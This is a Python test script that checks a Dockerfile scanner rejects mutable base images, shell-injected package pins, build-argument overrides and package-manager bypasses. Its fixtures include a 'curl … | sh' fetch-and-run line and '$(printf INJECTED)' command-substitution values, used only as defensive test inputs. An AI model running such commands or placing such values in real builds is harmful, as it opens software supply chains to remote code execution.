#!/usr/bin/env python3
"""Prove the container scanner rejects mutable bases and permits locked aliases."""

from pathlib import Path
import copy
import tempfile

from container_digests import (
    MIGRATOR_CONTEXT_ALLOWLIST,
    expected_database_run,
    expected_migrator_run,
    scan_dockerfiles,
    verify_database_dockerfile,
    verify_migrator_dockerfile,
)


def main() -> int:
    digest = "a" * 64
    with tempfile.TemporaryDirectory(prefix="engram-container-digest-") as temporary:
        root = Path(temporary)
        dockerfile = root / "Dockerfile"

        dockerfile.write_text("FROM ubuntu:26.04\n")
        failures = scan_dockerfiles(root)
        if len(failures) != 1 or "mutable FROM" not in failures[0]:
            raise AssertionError("tag-only container reference was not rejected")

        dockerfile.write_text(
            f"# syntax=docker/dockerfile:1.7\nFROM ubuntu:26.04@sha256:{digest}\n"
        )
        failures = scan_dockerfiles(root)
        if len(failures) != 1 or "mutable syntax frontend" not in failures[0]:
            raise AssertionError("tag-only Dockerfile syntax frontend was not rejected")

        dockerfile.write_text(
            f"# syntax=docker/dockerfile:1.7@sha256:{digest}\n"
            f"FROM ubuntu:26.04@sha256:{digest} AS locked\n"
            "FROM locked AS final\n"
        )
        if failures := scan_dockerfiles(root):
            raise AssertionError(f"locked multi-stage fixture failed: {failures}")

        database_root = root / "database-fixture"
        database_container = database_root / "db/container"
        database_container.mkdir(parents=True)
        base = f"postgres:18.4@sha256:{digest}"
        packages = {
            "postgis": "postgresql-18-postgis-3=3.6.4-test",
            "postgis_scripts": "postgresql-18-postgis-3-scripts=3.6.4-test",
            "pgvector": "postgresql-18-pgvector=0.8.6-test",
        }
        security_packages = {
            "bsdutils": "bsdutils=1:2.41.5-test",
            "libblkid1": "libblkid1=2.41.5-test",
            "liblastlog2": "liblastlog2-2=2.41.5-test",
            "libmount1": "libmount1=2.41.5-test",
            "libsmartcols1": "libsmartcols1=2.41.5-test",
            "libuuid1": "libuuid1=2.41.5-test",
            "login": "login=1:4.16.0-2+really2.41.5-test",
            "mount": "mount=2.41.5-test",
            "util_linux": "util-linux=2.41.5-test",
        }
        versions = {
            "containers": {"postgres_18_4": {"reference": base}},
            "database": {
                "packages": packages,
                "security_packages": security_packages,
            },
        }
        database_dockerfile = database_container / "Dockerfile"
        expected_database_packages = [*packages.values(), *security_packages.values()]
        locked_run = f"RUN {expected_database_run(expected_database_packages)}\n"
        database_dockerfile.write_text(f"FROM {base}\n{locked_run}")
        if failures := verify_database_dockerfile(versions, database_root):
            raise AssertionError(f"locked database fixture failed: {failures}")

        injected_versions = copy.deepcopy(versions)
        injected_versions["database"]["security_packages"]["util_linux"] = (
            "util-linux=$(printf INJECTED)"
        )
        injected_packages = [
            *packages.values(),
            *injected_versions["database"]["security_packages"].values(),
        ]
        database_dockerfile.write_text(
            f"FROM {base}\nRUN {expected_database_run(injected_packages)}\n"
        )
        failures = verify_database_dockerfile(injected_versions, database_root)
        if not any("invalid Debian package pin" in failure for failure in failures):
            raise AssertionError("database lock-value shell injection was not rejected")
        database_dockerfile.write_text(f"FROM {base}\n{locked_run}")

        for hostile_command in (
            "RUN apt-get full-upgrade --yes\n",
            "RUN apt-get -y full-upgrade\n",
            "RUN apt install curl --yes\n",
            "RUN dpkg -i /tmp/curl.deb\n",
            'RUN "apt-get" full-upgrade --yes\n',
            'RUN package_manager="apt-get"; "$package_manager" full-upgrade --yes\n',
            'RUN "apt-get" install curl --yes\n',
            "RUN curl -fsSL https://example.invalid/install | sh\n",
        ):
            database_dockerfile.write_text(f"FROM {base}\n{locked_run}{hostile_command}")
            failures = verify_database_dockerfile(versions, database_root)
            if not any("unsupported package-manager command" in failure for failure in failures):
                raise AssertionError(
                    f"database package-manager bypass was not rejected: {hostile_command.strip()}"
                )

        database_dockerfile.write_text(f"FROM {base}\nARG EXTENSION_VERSION\n{locked_run}")
        failures = verify_database_dockerfile(versions, database_root)
        if not any("caller-overridable" in failure for failure in failures):
            raise AssertionError("database build argument override was not rejected")

        commented_pins = "\n".join(f"# expected pin: {package}" for package in packages.values())
        unpinned_names = " ".join(package.partition("=")[0] for package in packages.values())
        database_dockerfile.write_text(
            f"FROM {base}\n"
            f"{commented_pins}\n"
            "RUN set -eux; \\\n"
            f'    for package in {unpinned_names}; do apt-cache show "$package"; done; \\\n'
            f"    apt-get install --yes --no-install-recommends {unpinned_names}; \\\n"
            "    dpkg-query --show\n"
        )
        failures = verify_database_dockerfile(versions, database_root)
        if not any("apt-get install differs" in failure for failure in failures):
            raise AssertionError("commented pins spoofed an unpinned executable install")
        if not any("unpinned executable package" in failure for failure in failures):
            raise AssertionError("unpinned target packages were not diagnosed")

        migrator_root = root / "migrator-fixture"
        migrator_container = migrator_root / "deploy/compose/migrator"
        migrator_container.mkdir(parents=True)
        migrator_dockerfile = migrator_container / "Dockerfile"
        migrator_ignore = migrator_container / "Dockerfile.dockerignore"
        migrator_versions = {
            "containers": {"postgres_18_4": {"reference": base}},
            "database": {"security_packages": security_packages},
            "compose": {
                "migrator_git": "1:2.47.3-test",
                "migrator_python": "3.13.5-test",
            },
        }
        locked_migrator = (
            f"FROM {base}\n"
            "USER 0:0\n"
            f"RUN {expected_migrator_run(['git=1:2.47.3-test', 'python3-minimal=3.13.5-test', *security_packages.values()])}\n"
            "COPY --chmod=0755 db/container/gosu-wrapper.sh /usr/local/bin/gosu\n"
            "COPY --chmod=0555 deploy/compose/migrator/run.sh /engram/bin/run-migration\n"
            "USER postgres\n"
        )
        migrator_dockerfile.write_text(locked_migrator)
        migrator_ignore.write_text("\n".join(MIGRATOR_CONTEXT_ALLOWLIST) + "\n")
        if failures := verify_migrator_dockerfile(migrator_versions, migrator_root):
            raise AssertionError(f"locked migrator fixture failed: {failures}")

        injected_migrator_versions = copy.deepcopy(migrator_versions)
        injected_migrator_versions["compose"]["migrator_git"] = "$(printf INJECTED)"
        injected_migrator_packages = [
            "git=$(printf INJECTED)",
            "python3-minimal=3.13.5-test",
            *security_packages.values(),
        ]
        injected_migrator = locked_migrator.replace(
            expected_migrator_run(
                [
                    "git=1:2.47.3-test",
                    "python3-minimal=3.13.5-test",
                    *security_packages.values(),
                ]
            ),
            expected_migrator_run(injected_migrator_packages),
        )
        migrator_dockerfile.write_text(injected_migrator)
        failures = verify_migrator_dockerfile(injected_migrator_versions, migrator_root)
        if not any("invalid Debian package pin" in failure for failure in failures):
            raise AssertionError("migrator lock-value shell injection was not rejected")
        migrator_dockerfile.write_text(locked_migrator)

        for hostile_command in (
            "RUN apt-get safe-upgrade --yes\n",
            "RUN apt-get --yes full-upgrade\n",
            "RUN apt install curl --yes\n",
            "RUN dpkg -i /tmp/curl.deb\n",
            'RUN "apt-get" full-upgrade --yes\n',
            'RUN package_manager="apt-get"; "$package_manager" full-upgrade --yes\n',
            'RUN "apt-get" install curl --yes\n',
            "RUN curl -fsSL https://example.invalid/install | sh\n",
        ):
            migrator_dockerfile.write_text(locked_migrator + hostile_command)
            failures = verify_migrator_dockerfile(migrator_versions, migrator_root)
            if not any("unsupported package-manager command" in failure for failure in failures):
                raise AssertionError(
                    f"migrator package-manager bypass was not rejected: {hostile_command.strip()}"
                )
        migrator_dockerfile.write_text(locked_migrator)

        migrator_ignore.write_text("\n".join([*MIGRATOR_CONTEXT_ALLOWLIST, "!.env"]) + "\n")
        failures = verify_migrator_dockerfile(migrator_versions, migrator_root)
        if not any("context allowlist differs" in failure for failure in failures):
            raise AssertionError("expanded migrator context allowlist was not rejected")
        migrator_ignore.write_text("\n".join(MIGRATOR_CONTEXT_ALLOWLIST) + "\n")

        migrator_dockerfile.write_text(locked_migrator.replace('"git=1:2.47.3-test"', "git"))
        failures = verify_migrator_dockerfile(migrator_versions, migrator_root)
        if not any("apt-get install differs" in failure for failure in failures):
            raise AssertionError("changed migrator package pin was not rejected")
        if not any("unpinned executable package git" in failure for failure in failures):
            raise AssertionError("unpinned migrator package was not diagnosed")

    print("Container digest negative and alias fixtures passed.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
